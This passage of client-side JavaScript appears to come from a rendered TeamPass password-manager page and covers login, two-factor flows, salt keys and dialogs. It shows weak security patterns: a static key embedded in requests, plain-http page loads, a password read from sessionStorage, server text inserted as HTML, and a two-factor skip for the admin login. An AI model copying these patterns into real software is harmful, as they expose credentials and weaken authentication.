            if ((user2FaMethod === "yubico" && $("#yubiko_key").val() === "")
                || (user2FaMethod === "google" && $("#ga_code").val() === "")
            ) {
                return false;
            }
        } else {
            if ($("#ga_code").val() !== "" || $("#yubiko_key").val() !== "") {
                user2FaMethod = true;
            } else {
                return false;
            }
        }

        // launch identification
        $("#pw, #login").removeClass("ui-state-error");
        $("#ajax_loader_connexion").show();

        //create random string
        var randomstring = CreateRandomString(10);

        // get timezone
        var d = new Date();
        var TimezoneOffset = d.getTimezoneOffset()*60;

        // Get 2fa
        $.post(
            "sources/identify.php",
            {
                type : "get2FAMethods"
            },
            function(fa_methods) {
                var data = {
                    login               : $("#login").val(),
                    pw                  : $("#pw").val(),
                    duree_session       : $("#duree_session").val(),
                    screenHeight        : $("body").innerHeight(),
                    randomstring        : randomstring,
                    TimezoneOffset      : TimezoneOffset,
                    client              : "",
                    user_2fa_selection  : user2FaMethod,
                    login_sanitized     : sanitizeString($("#login").val()),
                    pw_sanitized        : sanitizeString($("#pw").val()),
                };

                user2FaMethod = fa_methods[0].method;
                data.user_2fa_selection = user2FaMethod;

                // Google 2FA
                if (user2FaMethod === "agses" && $("#agses_code").val() !== undefined) {
                    data["agses_code"] = $("#agses_code").val();
                }

                // Google 2FA
                if (user2FaMethod === "google" && $("#ga_code").val() !== undefined) {
                    data["GACode"] = $("#ga_code").val();
                }

                // Yubico
                if (user2FaMethod === "yubico" && $("#yubiko_key").val() !== undefined) {
                    data["yubico_key"] = $("#yubiko_key").val();
                    data["yubico_yubico_user_idkey"] = $("#yubico_user_id").val();
                    data["yubico_user_key"] = $("#yubico_user_key").val();
                }

                // Handle if DUOSecurity is enabled
                if (user2FaMethod === "agses" && $("#agses_code").val() === "") {
                    startAgsesAuth();
                } else if (user2FaMethod !== "duo" || ($("#login").val() === "admin" && fa_methods[0].admin_2fa_required === "0")) {
                    identifyUser(redirect, psk, data, randomstring);
                } else {
                    // Handle if DUOSecurity is enabled
                    $("#duo_data").val(window.btoa(JSON.stringify(data)));
                    loadDuoDialog();
                }
            },
            "json"
        );
    }

    //Identify user
    function identifyUser(redirect, psk, data, randomstring)
    {
        // Check if session is still existing
        $.post(
            "sources/checks.php",
            {
                type : "checkSessionExists"
            },
            function(check_data) {
                if (check_data === "1") {
                    //send query
                    $.post(
                        "sources/identify.php",
                        {
                            type : "identify_user",
                            data : prepareExchangedData(JSON.stringify(data), "encode", "154955265")
                        },
                        function(data) {
                            if (data[0].value === randomstring) {
                                $("#connection_error").hide();
                                //redirection for admin is specific
                                if (data[0].user_admin === "1") {
                                    window.location.href="index.php?page=manage_main";
                                } else if (data[0].initial_url !== "") {
                                    window.location.href=data[0].initial_url;
                                } else {
                                    window.location.href = "index.php?page=items";
                                }
                            } else if (data[0].value === "user_is_locked") {
                                $("#connection_error").html("This account is locked").show();
                            } else if (data[0].value === "bad_psk") {
                                $("#ajax_loader_connexion").hide();
                                $("#connection_error").html("This personal Saltkey is not correct!").show();
                            } else if (data[0].value === "bad_psk_confirmation") {
                                $("#ajax_loader_connexion").hide();
                                $("#connection_error").html("The personal saltkey confirmation is not correct!").show();
                            } else if (data[0].value === "psk_required") {
                                $("#ajax_loader_connexion").hide();
                                $("#connection_error").html("The personal saltkey is required!");
                                $("#connection_error, #connect_psk_confirm").show();
                            } else if (data[0].value === "user_not_exists") {
                                $("#connection_error").html("Login credentials do not correspond!").show();
                            } else if (!isNaN(parseFloat(data[0].value)) && isFinite(data[0].value)) {
                                $("#connection_error").html("Number of login attempts&nbsp;1").show();
                            } else if (data[0].value === "error") {
                                $("#mysql_error_warning").html(data[0].text).show();
                                $("#div_mysql_error").show().dialog("open");
                            } else if (data[0].value === "false_onetimepw") {
                                $("#connection_error").html("Wrong One-time password!").show();
                            } else if (data[0].pwd_attempts >=3 ||data[0].error === "bruteforce_wait") {
                                // now user needs to wait 10 secs before new passwd
                                $("#connection_error").html("Login credentials incorrect!<br>Please wait 10 seconds before next attempt").show();
                            } else if (data[0].error === "bad_credentials") {
                                $("#connection_error").html("Login credentials do not correspond!").show();
                            } else if (data[0].error === "ga_code_wrong") {
                                $("#connection_error").html("The Google Authenticator code is wrong").show();
                            } else if (data[0].value === "agses_error") {
                                $("#connection_error").html(data[0].error).show();
                            } else if (data[0].error === "ga_temporary_code_wrong") {
                                $("#connection_error").html("The Google Authenticator code is wrong").show();
                            } else if (data[0].error === "ga_temporary_code_correct") {
                                $("#ga_code").val("").focus();
                                $("#2fa_new_code_div").html(data[0].value+"<br />Flash this QR code with your mobile device, enter the 2Factor Authentication code and click `Enter` button.").show();
                            } else if (data[0].value === "install_error") {
                                $("#connection_error").html(data[0].error).show();
                            } else if (data[0].value === "no_user_yubico_credentials") {
                                $("#yubico_credentials_div").removeClass("hidden");
                                $("#yubico_user_id").focus();
                            } else if (data[0].value === "bad_user_yubico_credentials") {
                                $("#connection_error").html("Wrong Yubico information").show();
                                if ($("#yubico_credentials_div").hasClass("hidden")) {
                                    $("#show_yubico_credentials").removeClass("hidden");
                                    $("#yubico_link").click(function() {
                                        $("#yubico_credentials_div").removeClass("hidden");
                                        $("#show_yubico_credentials").addClass("hidden");
                                    });
                                }
                            } else if (data[0].value === "2fa_not_set") {
                                $("#connection_error").html("Login credentials do not correspond!").show();
                            } else {
                                $("#connection_error").html("Login credentials do not correspond!").show();
                            }

                            // Clear Yubico
                            if ($("#2fa_user_selection").val() === "yubico" && $("#yubiko_key").length > 0) {
                                $("#yubiko_key").val("");
                            }

                            // Clear Google
                            if ($("#2fa_user_selection").val() === "google" && $("#ga_code").length > 0) {
                                $("#ga_code").val("");
                            }

                            $("#ajax_loader_connexion").hide();
                        },
                        "json"
                   );
                } else {
                    // No session was found, warn user
                    // Attach the CSRFP tokenn to the form to prevent against error 403
                    var csrfp = check_data.split(";");
                    $("#form_identify").append(
                        "<input type='hidden' name='"+csrfp[0]+"' value='"+csrfp[1]+"' />" +
                        "<input type='hidden' name='auto_log' value='1' />"
                    );

                    // Warn user
                    $("#main_info_box_text").html("<span ='fa fa-warning fa-lg'></span>&nbsp;Browser session is now expired. The page will be automatically reloaded in 2 seconds.");
                    $("#main_info_box").show().position({
                        my: "center",
                        at: "center top+75",
                        of: "#top"
                    });

                    // Delay page submit
                    $(this).delay(2000).queue(function() {
                        $("#form_identify").submit();
                        $(this).dequeue();
                    });
                }
            }
        );
    }

    function getGASynchronization()
    {
        if ($("#login").val() != "" && $("#pw").val() != "") {
            $("#ajax_loader_connexion").show();
            $("#connection_error").hide();
            $("#div_ga_url").hide();
            data = '{"login":"'+sanitizeString($("#login").val())+'" ,'+
                   '"pw":"'+sanitizeString($("#pw").val())+'"}';
            //send query
            $.post(
                "sources/main.queries.php",
                {
                    type : "ga_generate_qr",
                    data : prepareExchangedData(data, "encode", "154955265"),
                    send_email : "1"
                },
                function(data) {
                    if (data[0].error === "0") {
                        $("#div_ga_url").show();
                    } else if (data[0].error === "not_allowed") {
                        $("#connection_error").html("This has been disabled. Please request new code to your Administrator.").show();
                        $("#div_ga_url").hide();
                    } else if (data[0].error === "no_user") {
                        $("#connection_error").html("Login credentials do not correspond!").show();
                        $("#div_ga_url").hide();
                    } else if (data[0].error === "no_email") {
                        $("#connection_error").html("This user has no email address set!").show();
                        $("#div_ga_url").hide();
                    } else {
                        $("#connection_error").html("Bad password for this account!").show();
                        $("#div_ga_url").hide();
                    }
                    $("#ajax_loader_connexion").hide();
                },
                "json"
            );
        } else {
            $("#connection_error").html("You need to enter your login credentials").show();
        }
    }

    function send_user_new_temporary_ga_code() {
        // Check login and password
        if ($("#login").val() === "" || $("#pw").val() === "") {
            $("#connection_error").html("You need to enter your login credentials").show();
            return false;
        }
        $("#div_loading").show();
        $("#connection_error").html("").hide();

        data = '{"login":"'+sanitizeString($("#login").val())+'" ,'+
                   '"pwd":"'+sanitizeString($("#pw").val())+'"}';

        $.post(
            "sources/main.queries.php",
            {
                type : "ga_generate_qr",
                data : prepareExchangedData(data, "encode", "154955265"),
                send_email : "1"
            },
            function(data) {
                if (data[0].error === "0") {
                    $("#div_dialog_message").html(data[0].msg).dialog("open");
                } else if (data[0].error === "no_user") {
                    $("#connection_error").html("Login credentials do not correspond!")
                        .show().delay(3000).fadeOut(500);
                } else if (data[0].error === "not_allowed") {
                    $("#connection_error").html("This setting is disabled by Administrator")
                        .show().delay(3000).fadeOut(500);
                } else if (data[0].error === "no_email") {
                    $("#connection_error").html("This user has no email address set!").show();
                    $("#div_ga_url").hide();
                } else {

                }
                $("#div_loading").hide();
            },
            "json"
        );
    }

    function loadProfileDialog()
    {
        $("#dialog_user_profil").dialog({
            open: function(event, ui) {
                loadHtml("http://pass.mofo.org/profile.php?key=154955265", "div_user_profil");
            },
            close: function() {
                // in case of user changed language then reload the current page
                if ($("#userlanguage_0").text() !== "english") {
                    var url = window.location.href;
                    if (url.indexOf("?") > -1) {
                        url += "&language=" + $("#userlanguage_0").text();
                    } else {
                        url += "?language=" + $("#userlanguage_0").text();
                    }
                    document.location.href = url;
                }
            }
        }).dialog("open");
    }

    /**
     * Permits to load the content of a page inside a div
     */
    function loadHtml(url, div_id)
    {
        $("#" + div_id).load(
            url,
            null,
            function(responseText, textStatus, xhr) {
                if (textStatus === "error") {
                    alert("Error while loading " + url + "\n\n"+responseText);
                }
            }
        );
    }

    /*
    * Clean disconnection of user for security reasons.
    *
       $(window).bind("beforeunload", function() {
        if ($("#menu_action").val() == "") {
            sessionStorage.clear();
            //Forces the disconnection of the user
            $.ajax({
                type: "POST",
                url : "error.php",
                data : "session=expired"
            });
        }
    });*/

    function displayItemNumber (item_id, tree_id)
    {
        if (window.location.href.indexOf("page=items") == -1) {
            location.replace("http://pass.mofo.org/index.php?page=items&group="+tree_id+"&id="+item_id);
        } else {
            $("#items_list").html("<ul class='liste_items' id='full_items_list'></ul>");
            AfficherDetailsItem(item_id);
            if (tree_id != $("#hid_cat").val()) {
                ListerItems(tree_id);
            }
        }
    }

    function refreshListLastSeenItems()
    {
        // refresh list of last items seen
        if ("154955265" == "") return false;
        $.post(
            "sources/main.queries.php",
            {
                type    : "refresh_list_items_seen",
                key        : "154955265"
            },
            function(data) {
                data = $.parseJSON(data);
                //check if format error
                if (data.error == "") {
                    if (data.html_json === null) {
                        $("#last_seen_items_list").html("<li>None</li>");
                    } else {
                        // Prepare HTML
                        var html_list = "";
                        $.each(data.html_json, function(i, value) {
                           html_list += "<li onclick='displayItemNumber("+value.id+", "+value.tree_id+")'><i class='fa fa-hand-o-right'></i>&nbsp;"+value.label+"</li>";
                        });
                        $("#last_seen_items_list").html(html_list);
                    }

                    // rebuild menu
                    $("#menu_last_seen_items").menu("refresh");

                    // show notification
                    if (data.existing_suggestions != 0) {
                        blink("#menu_button_suggestion", -1, 500, "ui-state-error");
                    }
                } else {
                    $("#main_info_box_text").html(data.error);
                    setTimeout(function(){$("#main_info_box").effect( "fade", "slow" );}, 1000);
                }
            }
        );
    }

    // DUO box - identification
    function loadDuoDialog()
    {
        // show dialog
        $("#dialog_duo").dialog({
            width: 600,
            height: 500,
            title: "DUO Security",
            open: function(event, ui) {
                loadHtml(
                    "http://pass.mofo.org/duo.load.php",
                    "div_duo"
                );
            }
        }).dialog("open");
    }

    // DUO box - wait
    function loadDuoDialogWait()
    {
        $("#div_duo").html("<center><i class=\"fa fa-cog fa-spin fa-2x\"></i><br /><br />Please wait!</center>");
        $("#dialog_duo").dialog({
            width: 400,
            height: 250,
            title: "DUO Security - Please wait! ..."
        }).dialog("open");
    }

    function ChangeMyPass()
    {
        if ($("#new_pw").val() != "" && $("#new_pw").val() == $("#new_pw2").val()) {
            if (parseInt($("#pw_strength_value").val()) >= parseInt($("#user_pw_complexity").val())) {
                //var data = "{\"new_pw\":\""+sanitizeString($("#new_pw").val())+"\"}";
                var data = {
                    new_pw  : $("#new_pw").val(),
                };

                $.post(
                    "sources/main.queries.php",
                    {
                        type                : "change_pw",
                        change_pw_origine   : "first_change",
                        complexity          : $("#user_pw_complexity").val(),
                        key                 : "154955265",
                        data                : prepareExchangedData(JSON.stringify(data), "encode", "154955265>")
                    },
                    function(data) {
                        if (data[0].error == "complexity_level_not_reached") {
                            $("#new_pw, #new_pw2").val("");
                            $("#change_pwd_error").addClass("ui-state-error ui-corner-all").show().html("<span>Insufficient password strength!></span>");
                        } else if (data[0].error == "pwd_hash_not_correct") {
                            $("#new_pw, #new_pw2").val("");
                            $("#change_pwd_error").addClass("ui-state-error ui-corner-all").show().html("<span>You are not allowed to do that!></span>");
                        } else {
                            location.reload(true);
                        }
                    },
                    "json"
                );
            } else {
                $("#change_pwd_error").addClass("ui-state-error ui-corner-all").show().html("Insufficient password strength!");
            }
        } else {
            $("#change_pwd_error").addClass("ui-state-error ui-corner-all").show().html("The passwords have to be identical!");
        }
    }

    /*
    **
    */
    function prepareMsgToDisplay(type, msg) {
        var html;
        if (type === "error") {
            html = "<i class='fa fa-warning fa-lg mi-red'></i>&nbsp;";

            if (msg === "not_allowed") {
                html += "You are not allowed to do that!";
            } else if (msg === "key_not_conform") {
                html += "Key verification for Query is not correct!";
            }
        } else if (type === "info") {
            html = "<i class='fa fa-info-circle fa-lg'></i>&nbsp;";
            if (msg === "done") {
                html += "Done!";
            }
        }

        return html;
    }

    /**
     *
     */
    function generateRandomKey(elem, size, numerals, lowercase, capitalize, symbols, secure) {
        size = size || 20;
        numerals = numerals || true;
        capitalize = capitalize || true;
        symbols = symbols || true;
        secure = secure || true;
        lowercase = lowercase || true;

        return $.post(
            "sources/main.queries.php",
            {
                type        : "generate_a_password",
                size        : size,
                numerals    : numerals,
                capitalize  : capitalize,
                lowercase  : lowercase,
                symbols     : symbols,
                secure      : secure
            },
            function(data) {
                data = prepareExchangedData(data , "decode", "154955265");
                if (elem !== "") {
                    $("#"+elem).val(data.key);
                } else {
                    return data.key;
                }
            }
        );
    }

    /**
     * [generateBugReport description]
     * @return [type] [description]
     */
    function generateBugReport() {
        $.post(
            "sources/main.queries.php",
            {
                type :    "generate_bug_report",
                browser_name: platform.name,
                browser_version: platform.version,
                os: platform.os.family,
                os_archi: platform.os.architecture,
                key:      "154955265"
            },
            function(data) {
                data = prepareExchangedData(data , "decode", "154955265");
                //console.log(data);

                // Prepare dialog content
                $("#mysql_error_warning")
                    .html(
                        "<textarea rows=\"45\" cols=\"100\" style=\"max-height:300px; min-height:300px; resize:none;\" id=\"bug_text\">" + data.html + "</textarea>" +
                        "<div class=\"ui-widget-content ui-state-focus\" style=\"margin-top:10px; padding:6px;\">Complete the content of the report, then copy it to clipboard and paste it in the Github new issue page" +
                        "<div style=\"margin-top:5px;\">" +

                        "<span class=\"fa-stack fa-lg tip\" id=\"select_bug_text\" title=\"Select all\" style=\"cursor:pointer;\">" +
                            "<span class=\"fa fa-square fa-stack-2x\"></span><span class=\"fa fa-paint-brush fa-stack-1x fa-inverse\"></span>" +
                        "</span>" +
                        "&nbsp;&nbsp;&nbsp;&nbsp;" +

                        "<a href=\"https://github.com/nilsteampassnet/TeamPass/issues/new\" target=\"_blank\">" +
                        "<span class=\"fa-stack fa-lg tip\" id=\"select_bug_text\" title=\"Open issue report in Github\">" +
                            "<span class=\"fa fa-square fa-stack-2x\"></span><span class=\"fa fa-github fa-stack-1x fa-inverse\"></span>" +
                        "</span></a>" +

                        "</div></div>"
                    );

                // Prepare selectall
                $("#select_bug_text").click(function() {
                    $("#bug_text").select();
                });

                // Add tooltips
                $(".tip").tooltipster({multiple: true});

                // Prepare dialog
                $("#div_mysql_error")
                    .dialog({
                        title: "Create new bug report",
                        buttons: [ {text: "Close", click: function() {$(this).dialog("close");}} ],
                        width: 800,
                        height: 530,
                    })
                    .dialog("open");
            }
        );
    }

    /*
    **
    */
    function startAgsesAuth()
    {
        // exclude if login is empty or Admin
        if ($("#login").val() === "" || $("#login").val() === "admin") return false;

        $("#pw").attr("disabled", true);

        // show a wait message
        $("#agses_cardid_div").after("<div class=\"ui-state-focus ui-corner-all\" id=\"tmp_agses_wait_div\" style=\"padding:5px; text-align:center; width:454px;\"><i class=\"fa fa-cog fa-spin fa-1x\"></i>&nbsp;Please wait ... contacting AGSES server.</div>");

        // send query
        $.post(
            "sources/identify.php",
            {
                type :    "identify_user_with_agses",
                login:    sanitizeString($("#login").val()),
                cardid:   sanitizeString($("#agses_cardid").val()),
                key:      "154955265"
            },
            function(data) {
                // init
                $("#pw").attr("disabled", false);
                $("#agses_flickercode_div").hide();
                $("#user_pwd").text("Password");

                if (data[0].error !== "" && data[0].agses_message === "") {
                // an error occured during query
                    if (data[0].error === "no_agses_info") {
                        data[0].error = "AGSES configuration data is missing";
                    }
                    $("#agses_cardid_div").after("<div class=\"ui-state-error ui-corner-all\" id=\"tmp_agses_div\" style=\"padding:5px; text-align:center; width:454px;\">ERROR: "+data[0].error+"</div>");
                    $("#tmp_agses_div").show(1).delay(3000).fadeOut(1000);
                } else if (data[0].error !== "" && data[0].agses_message === "none" && data[0].agses_status === "no_user_card_id") {
                    // Agses returned an error
                        $("#agses_cardid_div").show();
                        $("#agses_cardid").focus();

                        $("#agses_cardid_div").after("<div class=\"ui-state-error ui-corner-all\" id=\"tmp_agses_div\" style=\"padding:5px; text-align:center; width:454px;\">Please provide your AGSES Card ID</div>");
                        $("#tmp_agses_div").show(1).delay(3000).fadeOut(1000);
                } else if (data[0].agses_message !== "" && (data[0].agses_message.indexOf("ERROR ") === 0 || data[0].agses_status === "no_user_card_id")) {
                // Agses returned an error
                    $("#agses_cardid_div").show();
                    $("#agses_cardid").focus();

                    $("#agses_cardid_div").after("<div class=\"ui-state-error ui-corner-all\" id=\"tmp_agses_div\" style=\"padding:5px; text-align:center; width:454px;\">ERROR: "+data[0].agses_message+"</div>");
                    $("#tmp_agses_div").show(1).delay(3000).fadeOut(1000);
                } else if (data[0].agses_message !== "") {
                // show agses flicker
                    $("#agses_cardid_div").hide();
                    // check if already generated
                    if ($("#axs_canvas").data("agsesFlicker") !== undefined) {
                        $("#axs_canvas").agsesFlicker({
                            "message": data[0].agses_message,
                        });
                    } else {
                        // generateflickercode
                        $("#axs_canvas").agsesInit({
                            "message": data[0].agses_message,
                        });
                    }
                    $("#agses_flickercode_div, #agses_code").show();
                    //$("#user_pwd").text("Agses code");
                    $("#agses_code").val("").focus();

                } else if (data[0].agses_message === "") {
                // user needs to enter his user card id
                    $("#agses_cardid_div, #agses_code").show();
                    $("#user_pwd").text("Password");
                    $("#agses_cardid").focus();

                } else {
                // something wrong
                // typically the user login does not exist
                    $("#agses_flickercode_div, #agses_cardid_div").hide();
                    $("#user_pwd").text("Password");
                    $("#agses_cardid_div").after("<div class=\"ui-state-error ui-corner-all\" id=\"tmp_agses_div\" style=\"padding:5px; text-align:center; width:454px;\">ERROR: "+data[0].error+"</div>");
                    $("#tmp_agses_div").show(1).delay(3000).fadeOut(1000);
                }

                // remove wait message
                $("#tmp_agses_wait_div").remove();
                $("#ajax_loader_connexion").hide();
            },
            "json"
        );
    }

    $(function() {
        // In case that session was expired and login form was reloaded
        // Force the launchIdentify as if the user has clicked the button
        if ($("#auto_log").length > 0) {
            $("#but_identify_user").click();
        }

        // AGSES authentication
        if ($("#2fa_user_selection").val() === "agses" && $("#axs_canvas").length > 0) {
            // show the agsesflicker
            $("#login, #agses_cardid").blur(function() {
                // special check for agses_cardid
                // must contain 12 numbers
                if ($("#agses_cardid").val() === "") {
                    var agses_carid_error = "";
                    if ($("#agses_cardid").val().length !== 12) {
                        agses_carid_error = "Card ID MUST contain 12 numbers";
                    } else if (isNaN($("#agses_cardid").val())) {
                        agses_carid_error = "Card ID contains only numbers";
                    }

                    if (agses_carid_error !== "") {
                        $("#agses_cardid_div").after("<div class=\"ui-state-error ui-corner-all\" id=\"tmp_agses_div\" style=\"padding:5px; text-align:center; width:454px;\">ERROR: "+agses_carid_error+"</div>");
                        $("#tmp_agses_div").show(1).delay(2000).fadeOut(500);
                        $("#agses_cardid_div").show();
                        return false;
                    }
                }
                startAgsesAuth();
            })
        }

        // manage countdown for session expiration
        countdown();

        // load DUO login
        if ($("#2fa_user_selection").val() === "duo" && $("#duo_sig_response").val() !== "") {
            $("#login").val($("#duo_login").val());
            $("#pw").val($("#duo_pwd").val());

            // checking that response is corresponding to user credentials
            $.post(
                "sources/identify.php",
                {
                    type :            "identify_duo_user_check",
                    login:            sanitizeString($("#login").val()),
                    pwd:              sanitizeString($("#duo_pwd").val()),
                    sig_response:     $("#duo_sig_response").val()
                },
                function(data) {
                    var ret = data[0].resp.split("|");
                    if (ret[0] === "ERR") {
                        $("#div_duo").html("ERROR " + ret[1]);
                    } else {
                        // finally launch identification process inside Teampass.
                        loadDuoDialogWait();

                        $.post(
                            "sources/identify.php",
                            {
                                type :     "identify_user",
                                data :     prepareExchangedData(window.atob($("#duo_data").val()), "encode", "154955265")
                            },
                            function(data) {
                                $("#connection_error").hide();
                                //redirection for admin is specific
                                if (data[0].user_admin !== "1") {
                                    setTimeout(
                                        function(){
                                            window.location.href="index.php?page=items";
                                        },
                                        1
                                    );
                                } else {
                                    setTimeout(
                                        function(){
                                            window.location.href="index.php?page=manage_main";
                                        },
                                        1
                                    );
                                }
                            },
                            "json"
                        );
                    }
                },
                "json"
            );
        }

        $(".button, .btn").button();

        //TOOLTIPS
        $("#main *, #footer *, #icon_last_items *, #top *, button, .tip").tooltipster({
            maxWidth: 400,
            contentAsHTML: true,
            multiple: true
        });
        $("#user_session").val(sessionStorage.password);

        $(".menu").menu({
            icon: {},
            position: { my: "left top", at: "left bottom" },
            _closeOnDocumentClick: function( event ) {
                return true;
            }
        });

        //Display Tabs
        $("#item_edit_tabs, #item_tabs").tabs();

        //BUTTON
        $("#but_identify_user").hover(
            function() {
                $(this).addClass("ui-state-hover");
            },
            function() {
                $(this).removeClass("ui-state-hover");
            }
       ).mousedown(function() {
            $(this).addClass("ui-state-active");
        })
        .mouseup(function() {
                $(this).removeClass("ui-state-active");
        })
        .button()
        .css({ width:  "300px", "padding-top": "10px", "padding-bottom": "10px" });

        //WARNING FOR QUERY ERROR
        $("#div_mysql_error").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 700,
            height: 150,
            title: "SQL database error!",
            buttons: {
                "OK": function() {
                    $(this).dialog("close");
                }
            }
        });

        //DIALOG FOR USER PROFILE
        $("#dialog_user_profil").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 500,
            height: 520,
            title: "Your personal information",
            buttons: {
                "Report a bug": function() {
                    generateBugReport();
                },
                "Close": function() {
                    $(this).dialog("close");
                }
            },
            close: function() {
                $("#dialog_user_profil").dialog("option", "height", 430);
                $("#div_user_profil").html("<i class='fa fa-cog fa-spin fa-2x'></i>&nbsp;<b>Please wait!</b>");
            }
        });

        //MESSAGE DIALOG
        $("#div_dialog_message").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 400,
            height: 150,
            title: "Information",
            buttons: {
                "Close": function() {
                    $("#div_dialog_message").dialog("close");
                }
            },
            beforeClose: function(){
                $("#div_dialog_message_text").html("");
            },
            close: function() {
                $("#div_dialog_message_text").removeClass();
                $("#div_dialog_message").dialog("close");
            }
        });

        // DIALOG BOX FOR SETTING PERSONAL SALTKEY
        $("#div_set_personal_saltkey").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 500,
            height: 290,
            title: "Enter your personal salt key",
            open: function( event, ui ) {
                $("#input_personal_saltkey").val("");
                $("#psk_strength_value").val("");

                // show expected security level
                if ($("#expected_psk_complexPw").text() !== "") {
                    $("#expected_psk_complexPw").removeClass("hidden");
                } else {
                    $("#expected_psk_complexPw").addClass("hidden");
                }

                $("#set_personal_saltkey_warning").html("").hide();
            },
            buttons: {
                "Save": function() {
                    // Show spinner
                    $("#set_personal_saltkey_warning")
                        .html("<i class=\"fa fa-cog fa-spin fa-lg\"></i>&nbsp;Please wait!")
                        .removeClass("ui-state-error")
                        .show();

                    // Prepare data
                    var data = "{\"psk\":\""+sanitizeString($("#input_personal_saltkey").val())+"\" , \"score\":\""+$("#psk_strength_value").val()+"\"}";

                    //
                    $.post(
                        "sources/main.queries.php",
                        {
                            type    : "store_personal_saltkey",
                            data    : prepareExchangedData(data, "encode", "154955265"),
                            key     : "154955265"
                        },
                        function(data) {
                            // Is there an error?
                            if (data[0].error !== "") {
                                var error = "";
                                if (data[0].error === "key_not_conform") {
                                    error = "An unexpected error occurred!";
                                } else if (data[0].error === "security_level_not_reached") {
                                    error = "Expected level of security not reached!";
                                } else if (data[0].error === "psk_is_empty") {
                                    error = "The personal saltkey is required!";
                                } else if (data[0].error === "psk_not_correct") {
                                    error = "This personal Saltkey is not correct!";
                                }
                                // display error
                                $("#set_personal_saltkey_warning")
                                    .html(error)
                                    .stop(true,true)
                                    .show()
                                    .fadeOut(3000)
                                    .addClass("ui-state-error");
                            } else if (data[0].status === "security_level_not_reached_but_psk_correct") {
                                $("#set_personal_saltkey_warning")
                                    .html("Expected level of security not reached!<br>Due to policy change, you may need change your personal saltkey.<br>" +
                                        "<span style=\"margin-top:10px; font-family:italic;\"><a href=\"#\" onclick=\"loadProfileDialog();$('#div_set_personal_saltkey').dialog('close');\">Click to change</a></span>")
                                    .stop(true,true)
                                    .show();
                            } else {
                                $("#main_info_box_text").html("Done! ");
                                $("#main_info_box").show().position({
                                    my: "center",
                                    at: "center top+75",
                                    of: "#top"
                                });
                                setTimeout(function(){$("#main_info_box").effect( "fade", "slow" );}, 1000);
                                location.reload();
                            }
                        },
                        "json"
                    );
                },
                "Cancel": function() {
                    $(this).dialog("close");
                }
            }
        });

        // DIALOG BOX FOR CHANGING PERSONAL SALTKEY
        $("#div_change_personal_saltkey").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 450,
            height: 310,
            title: "Change my personal salt key",
            open: function() {
                $("#new_personal_saltkey, #new_personal_saltkey_confirm").val("");
                $("#old_personal_saltkey, #new_personal_saltkey_confirm")
                    .val("");
            },
            buttons: {
                "OK": function() {
                    $("#div_change_personal_saltkey_wait").show();
                    var data_to_share = "{\"sk\":\"" + sanitizeString($("#new_personal_saltkey").val()) + "\", \"old_sk\":\"" + sanitizeString($("#old_personal_saltkey").val()) + "\"}";

                    $("#div_change_personal_saltkey_wait_progress").html("  0%");

                    //Send query
                    $.post(
                        "sources/main.queries.php",
                        {
                            type            : "change_personal_saltkey",
                            data_to_share   : prepareExchangedData(data_to_share, "encode", "154955265"),
                            key             : "154955265"
                        },
                        function(data) {
                            data = prepareExchangedData(data , "decode", "154955265");
                            if (data.error == "no") {
                                changePersonalSaltKey(data_to_share, data.list, data.nb_total);
                            } else {

                            }
                            /*
                            $("#div_change_personal_saltkey_wait").hide();
                            $("#div_change_personal_saltkey").dialog("close");
                            */
                        }
                   );
                },
                "Cancel": function() {
                    $(this).dialog("close");
                }
            },
            close: function() {
                $("#div_change_personal_saltkey_wait").hide();
            }
        });

        // DIALOG FOR PSK
        $("#psk_confirm").focusout(function() {
            if ($("#psk_confirm").val() != $("#psk").val()) {
                $("#but_identify_user").prop("disabled", true);
                $("#psk, #psk_confirm").addClass("ui-state-error");
            } else {
                $("#but_identify_user").prop("disabled", false);
                $("#psk, #psk_confirm").removeClass("ui-state-error");
            }
        });

        // DIALOG BOX FOR ASKING PASSWORD
        $("#div_forgot_pw").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 400,
            height: 250,
            title: "Forgot your password?",
            buttons: {
                "Send": function() {
                    $("#div_forgot_pw_alert").html("");
                    $("#div_forgot_pw_status").show();
                    $.post(
                        "sources/main.queries.php",
                        {
                            type    : "send_pw_by_email",
                            email    : $("#forgot_pw_email").val(),
                            login    : $("#forgot_pw_login").val()
                        },
                        function(data) {
                            $("#div_forgot_pw_status").hide();
                            if (data[0].error != "") {
                                $("#div_forgot_pw_alert").html(data[0].message).addClass("ui-state-error").show();
                            } else {
                                $("#div_forgot_pw_alert").html("");
                                $("#div_dialog_message_text").html(data[0].message);
                                $("#div_forgot_pw").dialog("close");
                                $("#div_dialog_message").dialog("open");
                            }
                        },
                        "json"
                    );
                },
                "Cancel": function() {
                    $("#div_forgot_pw_alert").html("");
                    $("#forgot_pw_email").val("");
                    $(this).dialog("close");
                }
            }
        });

        // DIALOG for div_increase_session_time
        $("#div_increase_session_time").dialog({
            bgiframe: true,
            modal: true,
            autoOpen: false,
            width: 400,
            height: 150,
            title: "Extend session duration",
            buttons: {
                "Confirm": function() {
                    if (isInteger($("#input_session_duration").val()) && parseInt($("#input_session_duration").val()) > 0) {
                        IncreaseSessionTime("Done!", "Please wait!", $("#input_session_duration").val());
                        $("#div_increase_session_time").dialog("close");
                    } else {
                        $("#input_session_duration").addClass("ui-state-error");
                        setTimeout(
                            function() {
                                $("#input_session_duration").removeClass("ui-state-error");
                            },
                            3000
                        );

                    }
                },
                "Cancel": function() {
                    $(this).dialog("close");
                }
            },
            beforeClose: function(){
                $("#input_session_duration_warning").html("");
            },
            close: function() {
                $("#div_increase_session_time").dialog("close");
            }
        });

        //PREPARE MAIN MENU
        $("#main_menu button, #personal_menu_actions button").button();

        //PREPARE LANGUGAGE DROPDOWN
            $(".dropdown dt").click(function() {
                $(".dropdown dd ul").toggle();
            });

            $(".dropdown dd ul li a").click(function() {
                var text = $(this).html();
                $(".dropdown dt a span").html(text);
                $(".dropdown dd ul").hide();
                $("#result").html("Selected value is: " + getSelectedValue("sample"));
            });

            function getSelectedValue(id)
            {
                return $("#" + id).find("dt a span.value").html();
            }

            $(document).bind("click", function(e) {
                var $clicked = $(e.target);
                if (! $clicked.parents().hasClass("dropdown"))
                    $(".dropdown dd ul").hide();
            });
        //END

        $.ajaxSetup({
            error: function(jqXHR, exception) {
                if (jqXHR.status === 0) {
                    $("#div_dialog_message").show();
